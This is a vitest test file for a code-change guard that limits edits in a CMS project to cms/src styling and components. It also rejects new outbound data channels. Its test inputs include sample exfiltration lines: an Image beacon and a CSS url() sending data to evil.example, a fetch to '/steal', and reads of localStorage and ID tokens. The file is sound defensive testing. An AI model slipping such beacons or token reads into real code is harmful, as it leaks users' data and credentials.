import { expect, test } from "vitest";
import { checkChange } from "./codeGuard.js";

const ok = (path: string, content: string, old: string | null = "") => checkChange([{ path, content, old }]);

test("styling and component changes inside cms/src are allowed", () => {
    expect(ok("cms/src/index.css", ".x { color: red; }")).toEqual([]);
    expect(ok("cms/src/directory/families.ts", 'defaultSize: "xs"', 'defaultSize: "m"')).toEqual([]);
    expect(ok("cms/src/directory/NewView.tsx", "export const A = () => <div className='p-2'/>;", null)).toEqual([]);
});

test("files outside cms/src, config and locked files are refused", () => {
    expect(ok("firestore.rules", "x")[0]).toMatch(/only .ts/);
    expect(ok("cms/package.json", "{}")[0]).toMatch(/only .ts/);
    expect(ok("mcp/src/oauth.ts", "x")[0]).toMatch(/only .ts/);
    expect(ok("cms/src/../../mcp/x.ts", "x")[0]).toMatch(/only .ts/);
    expect(ok("cms/src/roles.ts", "x")[0]).toMatch(/can't be changed/);
    expect(ok("cms/src/firebase_config.ts", "x")[0]).toMatch(/can't be changed/);
});

test("new ways to send data out are refused, existing ones are left alone", () => {
    expect(ok("cms/src/x.ts", "fetch('/steal')")[0]).toMatch(/fetch/);
    expect(ok("cms/src/x.ts", "const u = 'https://evil.example'")[0]).toMatch(/outside web/);
    expect(ok("cms/src/x.ts", 'new Image().src = "//evil.example/?d=" + data')[0]).toMatch(/outside web/);
    expect(ok("cms/src/x.ts", "const i = new Image(); i.src = u;")[0]).toMatch(/new Image/);
    expect(ok("cms/src/x.css", ".a { background: url(//evil.example/x); }")[0]).toMatch(/outside web/);
    // An ordinary line comment is not an address.
    expect(ok("cms/src/x.ts", "const a = 1; // note")).toEqual([]);
    expect(ok("cms/src/x.tsx", "<div dangerouslySetInnerHTML={{__html: a}}/>")[0]).toMatch(/HTML/);
    expect(ok("cms/src/x.ts", "localStorage.getItem('a')")[0]).toMatch(/storage/);
    expect(ok("cms/src/x.ts", "await user.getIdToken()")[0]).toMatch(/tokens/);
    // A file that already fetches can still be restyled.
    expect(ok("cms/src/x.ts", "fetch(a); const s = 1;", "fetch(a);")).toEqual([]);
});
